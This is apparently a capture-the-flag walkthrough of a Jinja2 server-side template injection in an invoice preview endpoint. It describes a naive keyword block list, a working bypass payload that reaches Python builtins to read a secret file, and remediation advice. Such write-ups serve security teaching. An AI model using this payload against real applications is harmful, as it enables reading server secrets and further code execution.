# LedgerForge Invoice Template Studio — Walkthrough

## Vulnerability Mechanics
- `POST /api/invoice/preview` passes the `footer` string directly to `jinja2.Environment().from_string(footer).render(...)` after applying a naive substring filter blocking `{{`, `}}`, `__`, `import`, `subprocess`, `popen`, `eval`, `exec`, `open`, and `system`.
- Jinja2 executes `{% ... %}` statement blocks (`{% print(...) %}`), supports dynamic attribute resolution via the built-in `|attr(...)` filter, and builds banned keywords dynamically with the `~` concatenation operator.

## Exploitation Steps
1. Verify statement evaluation via `{% print(7*7) %}` (`{{ 7*7 }}` returns `400`).
2. Access `lipsum`'s `__globals__` -> `__builtins__` -> `open` via `|attr(...)` and `~`:
   ```jinja2
   {% set g = lipsum|attr('_'~'_globals_'~'_') %}{% set b = g['_'~'_builtins_'~'_'] %}{% print(b['op'~'en']('/run/secrets/eh_flag').read()) %}
   ```

## Remediation
- Never compile user-supplied strings with `from_string()`. Render fixed static templates from disk and pass untrusted text strictly via context parameters.
- If user templates are genuinely required, restrict to a logicless engine or `SandboxedEnvironment` with audited globals/filters.
